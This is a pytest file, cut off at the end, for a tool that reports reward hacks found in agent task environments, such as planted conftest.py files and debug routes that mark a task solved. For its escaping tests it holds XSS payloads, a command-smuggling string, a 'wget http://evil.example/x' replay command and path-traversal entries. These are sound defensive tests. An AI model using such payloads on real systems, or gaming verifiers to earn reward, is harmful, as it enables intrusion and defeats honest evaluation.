"""Tests for `gauntlet report` (audit/report.py, report_inputs.py, report_render.py).

Every run directory here is written by the code that writes them in real use: the pack runner, the bundle
writer, the corpus runner and `gauntlet audit --json`, with the two fake Docker daemons their own tests use. The
exceptions are the results of unknown producers, which have no writer here, and files damaged on purpose.
"""

import ast
import glob
import hashlib
import html
import html.parser
import json
import os
import random
import re
import shutil
import subprocess
import sys

import pytest

from gauntlet.audit import confirm as C
from gauntlet.audit import hackbench as H
from gauntlet.audit import probes, report, report_render
from gauntlet.audit import rules as rules_module
from gauntlet.audit.report import build, redact, to_json
from gauntlet.audit.report_inputs import load
from gauntlet.audit.report_render import _md_spans as md_spans
from gauntlet.audit.report_render import md_bold, md_code, md_fence, md_text, to_html, to_markdown
from gauntlet.cli import main
from test_confirm import STRICT, FakeBackend, Scenario, _corpus_fixture
from test_harbor import FakeDocker, make_pack, run_pack

DATE = "2026-12-15"
SIX = ["task-{:02d}".format(i) for i in range(6)]
EXPLOIT = "#!/bin/bash\ncurl -X POST localhost:8080/api/debug/pay\n"


# ------------------------------------------------------------------------------- runs, through the real writers

class PayingDocker(FakeDocker):
    """The harbor tests' fake daemon, whose verifier also pays for a planted conftest.py in the tasks named in
    `weak`."""

    def __init__(self, weak=()):
        super().__init__()
        self.weak = weak
        self.grade = lambda c: 1.0 if c["solved"] or c.get("planted") else 0.0

    def _cp(self, argv):
        name, _, dst = argv[2].partition(":")
        c = self.containers.get(name)
        if c and dst.endswith("conftest.py") and any("/" + w + ":" in c["image"] for w in self.weak):
            c["planted"] = True
        return super()._cp(argv)


def install_daemon(monkeypatch, weak=()):
    fake = PayingDocker(weak)
    monkeypatch.setattr(probes.subprocess, "run", fake.run)
    monkeypatch.setattr(probes.Docker, "available", staticmethod(lambda: True))
    for key in [k for k in os.environ if k.startswith("GAUNTLET_")]:
        monkeypatch.delenv(key)
    return fake


@pytest.fixture
def daemon(monkeypatch):
    return lambda weak=(): install_daemon(monkeypatch, weak)


CLAIM = {"class": "debug-route", "summary": "one POST to a debug route marks the order paid",
         "root_cause": "The app ships a debug route that sets the graded state.",
         "what_it_skips": "reading the inbox", "fix": "Remove the debug route.",
         "bypassed": [{"file": "tests/test_outputs.py", "lines": "1-2", "why": "any content passes"}]}


def bundle(task, out, scenario=None, strict=STRICT, exploit=EXPLOIT, finding_id="pay", claim=None, **kw):
    claim = dict(CLAIM, **(claim or {}))
    return C.confirm(task, exploit, strict_check=strict, backend=FakeBackend(scenario or Scenario()),
                     finding_id=finding_id, claim=claim, out=str(out), **kw)


def model_of(path, **kw):
    return build(load(str(path)), DATE, **kw)


def run_cli(*argv):
    with pytest.raises(SystemExit) as e:
        main(["report"] + [str(a) for a in argv])
    return e.value.code


def audit_json(task, path):
    path.parent.mkdir(parents=True, exist_ok=True)
    with pytest.raises(SystemExit):
        main(["audit", str(task), "--json", str(path)])


def write_json(path, obj):
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps(obj))
    return path


def read_json(path):
    with open(str(path)) as fh:
        return json.load(fh)


def finding(rule="XX1", severity="HIGH", kind="exploit", confirmed=False, **kw):
    return dict({"rule": rule, "severity": severity, "kind": kind, "title": "t", "detail": "d", "fix": "f",
                 "evidence": [], "confirmed": confirmed, "tier": "likely"}, **kw)


def rows(model, standing):
    return [r for r in model["findings"] if r["standing"] == standing]


# ------------------------------------------------------------------------------- what the numbers say

def test_static_pack_run_confirms_nothing_and_reports_shared_causes_once(tmp_path, daemon):
    daemon()
    out = tmp_path / "run"
    _, summary, _ = run_pack(make_pack(tmp_path, names=SIX), out, probe=False)
    m = model_of(out)
    h = m["headline"]
    assert (h["confirmed"]["tasks"], h["confirmed"]["of_tested"]) == (0, 0)
    assert h["tasks_with_a_result"] == 6 and h["suspected"]["of_read"] == 6
    # the pack runner already worked out what is the pack's and what is the tasks'; the report must agree with it
    assert sorted((p["rule"], p["count"], p["total"]) for p in m["pack_wide"]) == sorted(
        (f["rule"], f["pack"]["count"], f["pack"]["total"]) for f in summary["pack_level"]["findings"])
    assert not {p["rule"] for p in m["pack_wide"]} & {r["rule"] for r in m["findings"]}
    for text in (to_markdown(m), to_html(m)):
        assert "Static read only: nothing here is confirmed." in text
    assert not m["confirmed"] and all(r["proof"] == "source" for r in m["findings"])


def test_probe_hit_is_confirmed_once_and_not_by_the_five_criteria(tmp_path, daemon):
    daemon(weak=("bravo",))
    out = tmp_path / "run"
    run_pack(make_pack(tmp_path), out)
    m = model_of(out)
    c = m["headline"]["confirmed"]
    assert (c["tasks"], c["of_tested"], c["five_criteria"], c["one_probe_run"]) == (1, 3, 0, 1)
    row, = rows(m, "confirmed")
    assert (row["task"], row["rule"], row["proof"], row["level"]) == ("bravo", "GA112", "probe", "harness")
    assert (row["scores"]["exploit"], row["scores"]["official"], row["scores"]["nothing"]) == (1.0, 1.0, 0.0)
    assert m["statement"] == ("No exploit passed the five criteria. Confirmed here means that a probe earned the "
                              "reward once.")
    md = to_markdown(m)
    assert "Confirmed by one probe run, not by the five criteria." in md
    assert 'gauntlet audit "$TASK_DIR" --probe' in md and "pytest_runtest_makereport" in md
    assert "Write the number 42 to /app/out.txt" in md          # what the task asks
    assert "confirmed by all five criteria" not in md.lower()


def test_static_finding_says_when_its_probe_tried_and_failed(tmp_path, daemon):
    daemon()
    out = tmp_path / "run"
    run_pack(make_pack(tmp_path), out)
    m = model_of(out)
    row = next(r for r in rows(m, "suspected") if r["rule"] == "GA112")
    assert row["proof"] == "tried" and row["scores"]["exploit"] == 0.0 and row["scores"]["official"] == 1.0
    assert "the conftest probe tried this once and earned 0.000" in to_markdown(m)
    assert m["headline"]["confirmed"]["tasks"] == 0 and m["statement"].startswith("No hack was confirmed")


def test_five_criteria_claim_can_be_repeated_from_the_report(tmp_path, daemon):
    daemon()
    bundle(os.path.join(make_pack(tmp_path), "alpha"), tmp_path / "run" / "evidence")
    m = model_of(tmp_path / "run")
    assert m["headline"]["confirmed"] == {"tasks": 1, "of_tested": 1, "five_criteria": 1, "one_probe_run": 0,
                                          "reported_by_another_tool": 0}
    d, = m["confirmed"]
    assert d["exploit"]["text"] == EXPLOIT and d["strict_check"]["text"] == STRICT and not d["missing"]
    assert [x["status"] for x in d["criteria"]] == ["pass"] * 5 and [r["reward"] for r in d["runs"]] == [1.0] * 3
    for text in (to_markdown(m), html.unescape(to_html(m))):
        for part in (EXPLOIT.strip(), "def test_out():", "Write the number 42", "Remove the debug route.",
                     "The app ships a debug route that sets the graded state.", 'gauntlet confirm --task "$TASK_DIR"'):
            assert part in text
    assert m["fix_first"][0]["confirmed_tasks"] == 1


@pytest.mark.parametrize("scenario,strict,why", [
    (Scenario(exploit_rewards=[1.0, 1.0, 0.0]), STRICT, "criterion 5"),
    (Scenario(), None, "criterion 4"),
])
def test_incomplete_replay_is_suspected_and_says_what_is_missing(tmp_path, daemon, scenario, strict, why):
    daemon()
    bundle(os.path.join(make_pack(tmp_path), "alpha"), tmp_path / "run", scenario, strict)
    m = model_of(tmp_path / "run")
    assert m["headline"]["confirmed"]["tasks"] == 0 and m["headline"]["suspected"]["replay_incomplete"] == 1
    row, = m["findings"]
    assert (row["standing"], row["proof"]) == ("suspected", "replay") and row["proof_note"].startswith(why)
    assert "No hack was confirmed" in m["statement"] and why in to_markdown(m)


def test_rejected_claim_is_named_and_not_counted(tmp_path, daemon):
    daemon()
    bundle(os.path.join(make_pack(tmp_path), "alpha"), tmp_path / "run", Scenario(exploit_rewards=0.0))
    m = model_of(tmp_path / "run")
    assert not m["findings"] and m["headline"]["suspected"]["tasks"] == 0
    assert [r["id"] for r in m["claims_rejected"]] == ["pay"] and "not accepted (1)" in to_markdown(m)


def test_official_solution_not_run_is_said_next_to_the_claim(tmp_path, daemon):
    daemon()
    bundle(os.path.join(make_pack(tmp_path), "alpha"), tmp_path / "run", oracle_runnable=False, oracle_note="boots a VM")
    m = model_of(tmp_path / "run")
    row, = rows(m, "confirmed")
    assert row["proof_note"] == "4 of 5 criteria passed; the official solution was not run"
    md = to_markdown(m)
    assert "boots a VM" in md and "| not run |" in md


def test_edited_script_is_no_longer_confirmed(tmp_path, daemon):
    """The scores belong to the bytes that ran. A script changed afterwards did not earn them."""
    daemon()
    conf = bundle(os.path.join(make_pack(tmp_path), "alpha"), tmp_path / "run")
    with open(os.path.join(conf.bundle_dir, "exploit.sh"), "a") as fh:
        fh.write("echo harmless\n")
    m = model_of(tmp_path / "run")
    assert m["headline"]["confirmed"]["tasks"] == 0
    assert "exploit.sh changed after the replay" in rows(m, "suspected")[0]["proof_note"]


def test_bundle_that_only_says_confirmed_is_not_believed(tmp_path, daemon):
    daemon()
    conf = bundle(os.path.join(make_pack(tmp_path), "alpha"), tmp_path / "run", Scenario(exploit_rewards=[1.0, 0.0, 0.0]))
    path = str(tmp_path / "moved" / "pay" / "bundle.json")      # out of _unconfirmed/, where nothing is believed
    shutil.copytree(conf.bundle_dir, os.path.dirname(path))
    man = dict(read_json(path), tier="confirmed")
    for why in ("criterion 5", "1 of 3 run(s) reaching the target"):
        with open(path, "w") as fh:
            json.dump(man, fh)
        m = model_of(tmp_path / "moved")
        assert m["headline"]["confirmed"]["tasks"] == 0 and why in rows(m, "suspected")[0]["proof_note"]
        for c in man["criteria"]:       # next: a manifest whose criteria all say pass, over the same scores
            c["status"] = "pass"


@pytest.mark.parametrize("wrongly", [False, True])
def test_corpus_controls_are_not_hacks_and_an_accepted_one_is_a_warning(tmp_path, daemon, wrongly):
    daemon()
    corpus, out = str(tmp_path / "corpus"), tmp_path / "run"
    shutil.copytree(os.path.join(make_pack(tmp_path), "alpha"), os.path.join(corpus, "_pack", "task"))
    _corpus_fixture(corpus, "real-hack", "hack", "../_pack")
    _corpus_fixture(corpus, "bogus", "control", "../_pack")
    _corpus_fixture(corpus, "later", "hack", "../_pack", status="pending", pending=True)
    with open(os.path.join(corpus, "bogus", "exploit.sh"), "w") as fh:
        fh.write("#!/bin/bash\ntrue\n")
    pays = Scenario(exploit_rewards=lambda c: 1.0 if wrongly or "curl" in c.exploit_text else 0.0)
    res = H.run_corpus(corpus, out=str(out / "evidence"), backend=FakeBackend(pays))
    write_json(out / "corpus.json", res.to_dict())
    m = model_of(out)
    assert m["headline"]["confirmed"]["tasks"] == 1 and len(rows(m, "confirmed")) == 1
    assert m["controls"] == {"replayed": 1, "accepted": ["bogus"] if wrongly else []}
    assert [n["id"] for n in m["claims_not_replayed"]] == ["later"]
    assert ("**Warning.**" in to_markdown(m)) == wrongly


def test_one_task_seen_by_several_tools_is_one_task(tmp_path, daemon):
    """A pack run, a single audit, a bundle and the same claim as JSON in one directory: merged, not counted again."""
    daemon()
    pack, out = make_pack(tmp_path), tmp_path / "all"
    run_pack(pack, out / "pack-run", probe=False)
    conf = bundle(os.path.join(pack, "alpha"), out / "evidence")
    write_json(out / "claim.json", conf.to_dict())
    audit_json(os.path.join(pack, "alpha"), out / "alpha.json")
    m = model_of(out)
    assert m["headline"]["tasks_selected"] == 3 and len(rows(m, "confirmed")) == 1
    keys = [(r["task"], r["rule"], r["title"]) for r in m["findings"]]
    assert len(keys) == len(set(keys))


def test_every_finding_in_the_model_is_in_the_table(hostile):
    """The table is printed group by group: a finding in a group nobody prints would vanish without a word."""
    shown = {(stand, proof) for stand, proof, _ in report_render.GROUPS}
    for stand, proofs in (("confirmed", ("five_criteria", "probe", "reported")),
                          ("suspected", ("replay", "opening", "reported", "source", "tried")),
                          ("other", ("measured", "reported", "source"))):
        assert {(stand, p) for p in proofs} <= shown
    m = model_of(hostile)
    for part in (m["headline"]["confirmed"], m["headline"]["suspected"]):
        parts = [v for k, v in part.items() if k not in ("tasks", "of_tested", "of_read", "also_confirmed")]
        assert part["tasks"] and sum(parts) == part["tasks"]
    page = to_html(m)
    assert m["findings"] and all('<td data-label="Finding"><a class="id" href="#{0}">{0}</a></td>'.format(r["id"]) in page
                                 for r in m["findings"])


def test_harness_hack_confirmed_across_the_pack_is_a_pack_wide_issue(tmp_path, daemon):
    daemon(weak=SIX)
    out = tmp_path / "run"
    run_pack(make_pack(tmp_path, names=SIX), out)
    m = model_of(out)
    shared = [p for p in m["pack_wide"] if p["confirmed_tasks"]]
    assert [(p["rule"], p["count"], p["total"]) for p in shared] == [("GA112", 6, 6)]
    assert m["headline"]["pack_wide"]["confirmed"] == 1
    first = m["fix_first"][0]
    assert first["separate_verifier"] and first["confirmed_tasks"] == 6
    assert len([c for c in m["confirmed"] if c["rule"] == "GA112"]) == 1      # one write-up with a row per task


def test_fix_list_is_short_and_puts_confirmed_before_common(tmp_path, daemon):
    daemon(weak=("task-00",))
    out = tmp_path / "run"
    run_pack(make_pack(tmp_path, names=SIX), out)
    bundle(os.path.join(str(tmp_path / "pack"), "task-01"), out / "ev", exploit="#!/bin/bash\ncurl x\n")
    acts = model_of(out)["fix_first"]
    assert 2 <= len(acts) <= report.MAX_ACTIONS
    confirmed = [a["confirmed_tasks"] for a in acts]
    assert confirmed[:2] == [1, 1] and confirmed == sorted(confirmed, reverse=True)
    unproven = [a["tasks"] for a in acts if not a["confirmed_tasks"]]
    assert all(a["tasks"] == a["confirmed_tasks"] + a["unconfirmed_tasks"] for a in acts) and max(unproven or [0]) <= 6


# ------------------------------------------------------------------------------- what is not a hack stays out of the count

def test_hardened_example_has_no_hack(tmp_path):
    env = os.path.join(os.path.dirname(__file__), "..", "examples", "envs", "storefront-refund-hardened")
    audit_json(env, tmp_path / "run" / "a.json")
    m = model_of(tmp_path / "run")
    assert not rows(m, "confirmed") and not rows(m, "suspected")
    assert run_cli("--run", tmp_path / "run", "--fail-on", "HIGH", "--date", DATE) == 0


def test_measured_problems_that_paid_nothing_are_not_confirmed_hacks(tmp_path):
    write_json(tmp_path / "r" / "a.json", {
        "task": "demo", "path": "/nowhere/demo", "probed": True, "verdict": "FAIL", "anchors": {"nop": 0.0, "oracle": 0.4},
        "findings": [
            finding("GA105", "CRITICAL", confirmed=True, title="Confirmed: agent code read the verifier while being graded"),
            finding("GA306", "HIGH", "hygiene", True, title="Reference solution scores below its own bar"),
            finding("GA702", "MEDIUM", "artifact", True, title="An agent reached high reward without a hack")]})
    m = model_of(tmp_path / "r")
    assert m["headline"]["confirmed"]["tasks"] == 0 and m["headline"]["confirmed"]["of_tested"] == 1
    assert [(r["rule"], r["proof"]) for r in rows(m, "suspected")] == [("GA105", "opening")]
    assert {r["rule"] for r in rows(m, "other")} == {"GA306", "GA702"}
    assert "no reward was earned that way" in to_markdown(m)


def test_unknown_producer_is_reportable(tmp_path):
    write_json(tmp_path / "r" / "grader.json", {"tool": "gauntlet grader", "target": "judge.py", "findings": [
        finding("GR001", "CRITICAL", confirmed=True, title="Confirmed: empty answer scores full marks",
                scores={"exploit": 1.0, "official": 1.0, "nothing": 0.0}),
        finding("GR002", "weird", kind=None, title="Something else"), "not a finding", {"rule": None}]})
    write_json(tmp_path / "r" / "many.json", {"tool": "gauntlet sandbox", "results": [
        {"target": "box-a", "findings": []}, {"target": "box-b", "findings": [finding("SB1", confirmed="yes")]}]})
    m = model_of(tmp_path / "r")
    assert {t["task"] for t in m["tasks"]} == {"judge.py", "box-a", "box-b"}
    c, = rows(m, "confirmed")
    assert m["headline"]["confirmed"]["reported_by_another_tool"] == 1 and m["headline"]["confirmed"]["one_probe_run"] == 0
    assert c["proof"] == "reported" and c["scores"]["exploit"] == 1.0 and c["class"] == "empty answer scores full marks"
    assert [(r["rule"], r["proof"]) for r in rows(m, "suspected")] == [("SB1", "reported")]      # "yes" is not true
    odd, = [r for r in m["notes"] + m["findings"] if r["rule"] == "GR002"]
    assert (odd["severity"], odd["kind"]) == ("MEDIUM", "unstated") and odd["standing"] in ("other", "note")
    assert "Marked confirmed by another tool" in to_markdown(m)


def test_every_rule_has_a_short_class_and_a_fix_that_names_no_task():
    """The redacted report prints our own fixes as they are, so none may be assembled from a task's text."""
    seen = set()
    for path in glob.glob(os.path.join(os.path.dirname(rules_module.__file__), "*.py")):
        with open(path, encoding="utf-8") as fh:
            tree = ast.parse(fh.read())
        for node in ast.walk(tree):
            if isinstance(node, ast.Call) and getattr(node.func, "id", "") == "Finding" and node.args \
                    and isinstance(node.args[0], ast.Constant) and str(node.args[0].value).startswith("GA"):
                rule, fix = node.args[0].value, node.args[5]
                seen.add(rule)
                assert rule in report.CLASSES, rule
                assert not [n for n in ast.walk(fix) if isinstance(n, (ast.Call, ast.JoinedStr))], rule
    assert len(seen) > 40


# ------------------------------------------------------------------------------- partial input

def test_empty_directory_is_not_a_report(tmp_path, capsys):
    write_json(tmp_path / "r" / "notes.json", {"hello": 1})
    assert run_cli("--run", tmp_path / "r") == 2
    assert "no results in" in capsys.readouterr().err and os.listdir(str(tmp_path / "r")) == ["notes.json"]
    assert run_cli("--run", tmp_path / "missing") == 2
    assert run_cli("--run", tmp_path / "r", "--date", "yesterday") == 2


def test_half_finished_run_names_every_task_it_lacks(tmp_path, daemon):
    fake = daemon()
    out = tmp_path / "run"
    fake.pull_errors["acme/bravo:20251031"] = ["manifest unknown"] * 9      # no image to pull, and the build fails
    fake.on["build"] = lambda argv: (1, "", "failed to solve")
    run_pack(make_pack(tmp_path, names=("alpha", "bravo", "charlie", "delta")), out)
    os.replace(str(out / "tasks" / "charlie.json"), str(out / "tasks" / "charlie.running"))
    (out / "tasks" / "delta.json").write_text('{"schema": "gauntlet.pack-task/1", "sta')
    os.remove(str(out / "summary.json"))
    run = read_json(out / "run.json")
    run["invocations"][-1]["interrupted"] = True
    write_json(out / "run.json", run)
    m = model_of(out)
    assert {n["task"]: n["status"] for n in m["not_covered"]} == {
        "bravo": "error", "charlie": "unfinished", "delta": "unreadable"}
    h = m["headline"]
    assert (h["tasks_selected"], h["tasks_with_a_result"]) == (4, 1)
    assert "partial" in " ".join(m["ran"]) and "3 named below without a result" in to_markdown(m)
    # nothing that severe was found, but three tasks are unknown: not a pass
    assert run_cli("--run", out, "--fail-on", "confirmed", "--date", DATE) == 2


def test_run_with_no_result_at_all(tmp_path, daemon):
    daemon()
    out = tmp_path / "run"
    run_pack(make_pack(tmp_path), out, probe=False)
    for p in glob.glob(str(out / "tasks" / "*.json")):
        os.remove(p)
    m = model_of(out)
    assert m["statement"].startswith("No task has a result yet") and len(m["not_covered"]) == 3
    assert "No task has a result" in to_markdown(m) and "No task has a result" in to_html(m)


# ------------------------------------------------------------------------------- hostile content

LONE = chr(0xD800)      # half of a surrogate pair: legal in JSON, impossible to write as UTF-8
PAYLOADS = [
    "<script>alert(1)</script>", "</pre></code><img src=x onerror=alert(1)>", "\"><svg/onload=alert(1)>",
    "[click](javascript:alert(1))", "![x](http://evil.example/x.png)", "http://evil.example/auto", "www.evil.example",
    "<http://evil.example>", "a | b \\| c `| d", "```\n# Heading from a task\n```", "~~~\n- item", "`` ` ```` x",
    "**bold** _it_ ~~no~~", "# not a heading", "1. not a list", "&lt;b&gt; &#60;", "{{ site.secret }}",
    "\N{RIGHT-TO-LEFT OVERRIDE}gnp.exe", "zero\N{ZERO WIDTH SPACE}width", chr(27) + "[31mred", "line\rover",
    "@someone #12", "x" * 5000, LONE, "$x^2$", "---", "===", "</style><style>*{display:none}", "<!-- x", "]]>",
    "'; echo pwned #", chr(0xE0041) + "tag",
]


@pytest.fixture(scope="module")
def hostile(tmp_path_factory):
    """A run in which every string an environment controls is an attack on the reader."""
    tmp = tmp_path_factory.mktemp("hostile")
    everything = "\n".join(p for p in PAYLOADS if p != LONE)
    mp = pytest.MonkeyPatch()
    install_daemon(mp, ("alpha",))
    try:
        pack = make_pack(tmp, names=("alpha", "bravo"))
        evil = os.path.join(pack, "x`|<b>[a](http:evil)")
        shutil.copytree(os.path.join(pack, "bravo"), evil)
        with open(os.path.join(evil, "instruction.md"), "w", encoding="utf-8", newline="") as fh:
            fh.write(everything)
        with open(os.path.join(evil, "tests", "test_outputs.py"), "w", encoding="utf-8", newline="") as fh:
            fh.write("```\n</pre><script>alert(2)</script>\n````\n" + everything)
        run_pack(pack, tmp / "run" / "pack")
    finally:
        mp.undo()
    for i, p in enumerate(PAYLOADS):
        p = p if p != LONE else "lone"
        bundle(evil, tmp / "run" / "ev", exploit="#!/bin/bash\n" + everything + "\n# " + p, finding_id="claim-{}".format(i),
               claim={"class": p[:200], "summary": p, "root_cause": p, "what_it_skips": p, "fix": p, "bypassed": [
                   {"file": "tests/test_outputs.py", "lines": "1-4", "why": p}],
                   "pack": {"name": p[:80], "repo": "https://x.example/$(id)", "commit": "`id`"}})
    write_json(tmp / "run" / "other.json", {"tool": PAYLOADS[1], "gauntlet": PAYLOADS[0], "results": [
        {"target": p, "path": p, "findings": [finding(p, title=p, detail=p, fix=p, kind=kind, evidence=[p, p],
                                                      confirmed=c) for c, kind in ((True, "exploit"), (False, p))]}
        for p in PAYLOADS]})
    return tmp / "run"


class Page(html.parser.HTMLParser):
    """Reads the page strictly: a tag or attribute the renderer does not use on purpose is a failure."""

    TAGS = set("html head meta title style body main p h1 h2 h3 h4 dl dt dd div b span nav a ul ol li table thead tbody tr "
               "th td section strong code blockquote pre footer".split())
    ATTRS = {"lang", "charset", "http-equiv", "content", "name", "class", "id", "href", "scope", "colspan", "data-label",
             "tabindex"}

    def __init__(self, text):
        super().__init__(convert_charrefs=True)
        self.stack, self.text, self.ids, self.links = [], [], [], []
        self.feed(text)
        self.close()

    def handle_starttag(self, tag, attrs):
        assert tag in self.TAGS, tag
        for k, v in attrs:
            assert k in self.ATTRS, (tag, k)
            if k == "href":
                self.links.append(v)
            if k == "id":
                self.ids.append(v)
        if tag != "meta":
            self.stack.append(tag)

    def handle_endtag(self, tag):
        assert self.stack and self.stack.pop() == tag

    def handle_data(self, data):
        self.text.append(data)

    def handle_comment(self, data):
        raise AssertionError("a comment: " + data)


def hidden(text):
    """Characters that display as nothing, or change how the others display."""
    return {hex(ord(c)) for c in text if c not in "\n\t" and (
        ord(c) < 32 or 0x7F <= ord(c) < 0xA0 or 0x200B <= ord(c) <= 0x200F or 0x2028 <= ord(c) <= 0x202E
        or 0x2060 <= ord(c) <= 0x206F or 0xD800 <= ord(c) < 0xE000 or 0xE0000 <= ord(c) < 0xE0080)}


def test_hostile_html_is_text(hostile):
    text = to_html(model_of(hostile))
    page = Page(text)
    assert page.stack == [] and len(page.ids) == len(set(page.ids))
    assert page.links and all(x.startswith("#") and x[1:] in page.ids for x in page.links)
    assert text.count("<style>") == 1 and "url(" not in text and "@import" not in text
    assert "default-src &#x27;none&#x27;" in text
    body = "".join(page.text)
    assert "<script>alert(1)</script>" in body and "</style><style>*{display:none}" in body     # shown, as text
    assert "[U+202E]gnp.exe" in body and not hidden(text)
    assert "$(id)" not in body and "git clone" not in body     # a hostile repository never becomes a command to paste


def _outside_code(md):
    """The Markdown that a renderer would act on: fenced blocks and code spans removed by CommonMark's rules."""
    out, fence = [], None
    for line in md.split("\n"):
        m = re.match(r"(`{3,})(.*)$", line)
        if fence:
            if re.fullmatch(r"`{%d,}\s*" % len(fence), line):
                fence = None
            continue
        if m and "`" not in m.group(2):
            fence = m.group(1)
            continue
        assert not re.match(r" {0,3}~{3}", line)
        out.append(re.sub(r"(?<!`)(`+)(?!`)(.+?)(?<!`)\1(?!`)", "CODE", line))
    assert fence is None, "a fence was left open"
    return out


def test_hostile_markdown_is_text(hostile):
    md = to_markdown(model_of(hostile))
    lines = _outside_code(md)
    for line in lines:
        body = re.sub(r"^> ", "", line)
        assert not re.search(r"[<>\[\]~$@{`]|://|www\.", body), line
        assert "&" not in re.sub(r"&#\d+;", "", line), line
    ours = re.compile(r"#+ (Reward-hack report|What|Tasks without|Known claims|Findings$|Confirmed findings|[CSP]\d+|Scores$|"
                      r"The |Root|Fix|Evidence$|Repeat it$|Pack-wide|Method|Claims|\S.*: \d+ tasks?$)")
    assert not [ln for ln in lines if ln.startswith("#") and not ours.match(ln)]
    width, at = None, 0
    for line in lines:      # every row of a table has the columns of its header
        if line.startswith("|"):
            width = width or line.count("|")
            assert line.count("|") == width, line
            at += 1
        else:
            width = None
    assert at > 50 and not hidden(md)


def test_hostile_json_is_valid_and_ascii(hostile):
    text = to_json(model_of(hostile))
    text.encode("ascii")
    assert json.loads(text)["schema"] == "gauntlet.report/1" and "NaN" not in text


@pytest.mark.parametrize("text", ["", "`", "``", "a`b``c```d", "` x", "x `", "|", "\\|", "\\", "a\\|`|b", "```"])
def test_markdown_code_spans_and_fences_hold_any_text(text):
    for table in (False, True):
        out = md_code(text, table)
        if table and "|" in text:
            assert "|" not in out and html.unescape(out) == text
        elif text:
            ticks = re.match(r"`+", out).group(0)
            assert out.endswith(ticks) and ticks not in re.findall(r"`+", out[len(ticks):-len(ticks)])
    fence = md_fence(text)
    assert fence[0] == fence[-1] + "text" and fence[-1] not in text


def outside_code(line):
    """What CommonMark leaves outside code spans: a run of backticks closes only on a run of the same length."""
    out, i, runs = "", 0, [(m.start(), m.end()) for m in re.finditer(r"`+", line)]
    for start, end in runs:
        if start < i:
            continue
        close = next((r for r in runs if r[0] >= end and r[1] - r[0] == end - start), None)
        if close:
            out, i = out + line[i:start], close[1]
    return out + line[i:]


def test_touching_code_spans_do_not_let_markup_out():
    """`a` next to ``b`` is one run of three backticks, which closes neither: what they held would be markup."""
    assert outside_code("`` a` ```b```` ``_i_ ```") == "_i_ ```"          # the checker can see a leak
    rng = random.Random(7)
    atoms = ["`", "``", "```", "<img src=x>", "[a](http://e.x)", "**b**", "_i_", "~~s~~", "a", " ", "(", ")", ".", "\\"]
    known = ["[a](http://e.x).`````<img src=x>)``", "```\\``<img src=x>~~s~~", ".<img src=x>a.``_i_```_i_"]
    for text in known + ["".join(rng.choice(atoms) for _ in range(rng.randint(2, 9))) for _ in range(4000)]:
        half = len(text) // 2
        for out in (md_text(text), md_text(text, True), md_bold(text).replace("**", ""),
                    md_spans([text[:half], ("c", text), text[half:]])):
            assert not re.search(r"[`<>\[\]*_~\\]", outside_code(out)), (text, out)


def test_markdown_prose_keeps_plain_words_plain():
    assert md_text("Grade the exact amount, not only `status`.") == "Grade the exact amount, not only `status`."
    assert md_text("call os._exit(0) now.") == "call `os._exit(0)` now."
    assert md_text("- item", start=True).startswith("`-`") and md_text("1. item", start=True).startswith("`1.`")


def test_odd_values_do_not_stop_the_report(tmp_path):
    r = tmp_path / "r"
    r.mkdir()
    (r / "nan.json").write_text('{"task": "n", "probed": true, "verdict": "x", "anchors": {"nop": NaN, "oracle": Infinity, '
                                '"conftest": "1"}, "findings": [{"rule": "GA112", "confirmed": true, "kind": "exploit", '
                                '"severity": null, "evidence": {"a": 1}}, 7, null]}')
    (r / "deep.json").write_text("[" * 100000)
    (r / "list.json").write_text("[1, [], {}]")
    (r / "bytes.json").write_bytes(bytes([255, 254, 0]))
    os.symlink("/etc/hosts", str(r / "link.json"))
    m = model_of(r)
    assert json.loads(to_json(m)) and to_html(m) and to_markdown(m)
    assert rows(m, "confirmed")[0]["scores"]["exploit"] is None
    assert {i["file"] for i in m["inputs_ignored"]} == {"deep.json", "list.json", "bytes.json"}


def test_links_inside_a_bundle_are_not_followed(tmp_path, daemon):
    """A bundle from elsewhere must not be able to print a file of the reader's machine."""
    daemon()
    secret = tmp_path / "secret"
    secret.write_text("TOP SECRET")
    conf = bundle(os.path.join(make_pack(tmp_path), "alpha"), tmp_path / "run")
    path = os.path.join(conf.bundle_dir, "exploit.sh")
    os.remove(path)
    os.symlink(str(secret), path)
    man_path = os.path.join(conf.bundle_dir, "bundle.json")
    man = read_json(man_path)
    man["files"] += [{"path": "files/../../../../secret", "sha256": ""}, {"path": str(secret), "sha256": ""}]
    man["replay"]["command"] = "wget http://evil.example/x"
    with open(man_path, "w") as fh:
        json.dump(man, fh)
    m = model_of(tmp_path / "run")
    text = to_json(m) + to_markdown(m)
    assert "TOP SECRET" not in text and "evil.example" not in text
    assert "the exploit script is not among the files this report was given" in text


# ------------------------------------------------------------------------------- --redact

def test_redacted_report_gives_nothing_away(tmp_path, daemon, capsys):
    daemon(weak=("secret-alpha",))
    run = tmp_path / "run"
    pack = make_pack(tmp_path, names=("secret-alpha", "secret-bravo", "secret-charlie"))
    run_pack(pack, run / "pack")
    bundle(os.path.join(pack, "secret-bravo"), run / "ev", finding_id="pay-bravo",
           claim={"class": "POST /api/debug/pay", "fix": "Delete /api/debug/pay"})
    write_json(run / "o.json", {"tool": "acme scanner", "target": "secret-delta", "findings": [
        finding("ZZ9", confirmed=True, title="secret-delta pays for a path", fix="block a path")]})
    full, out = tmp_path / "full", tmp_path / "red"
    assert run_cli("--run", run, "--out", full, "--date", DATE) == 0
    capsys.readouterr()
    assert run_cli("--run", run, "--out", out, "--date", DATE, "--redact") == 0
    printed = capsys.readouterr().out.split("  wrote ")[0]
    assert "confirmed hacks" in printed and "secret-" not in printed and "are below" not in printed
    texts = {n: (out / n).read_text() for n in ("report.json", "report.md", "report.html")}
    for name, text in texts.items():
        for leak in ("secret-", "debug/pay", "curl", "pay-bravo", "conftest.py", "test_out", "number 42", "sha256:",
                     "acme scanner", "a path", "ZZ9", str(tmp_path), "Delete", "inbox", "acme/"):
            assert leak not in text, (name, leak)
    f, r = read_json(full / "report.json"), json.loads(texts["report.json"])
    assert r["redacted"] is True and r["headline"] == f["headline"] and len(r["findings"]) == len(f["findings"])
    ids = {t["task"]: t["redacted_id"] for t in f["tasks"]}
    assert {t["task"] for t in r["tasks"]} == set(ids.values()) and len(set(ids.values())) == 4
    assert sorted((x["task"], x["severity"], x["standing"]) for x in r["findings"]) == sorted(
        (ids[x["task"]], x["severity"], x["standing"]) for x in f["findings"])


def test_exploit_search_result_is_counted_once_and_its_fix_stays_out_of_a_redacted_report(tmp_path):
    """`gauntlet exploit` writes a finding and the bundle that proves it. The report must not list both, and a
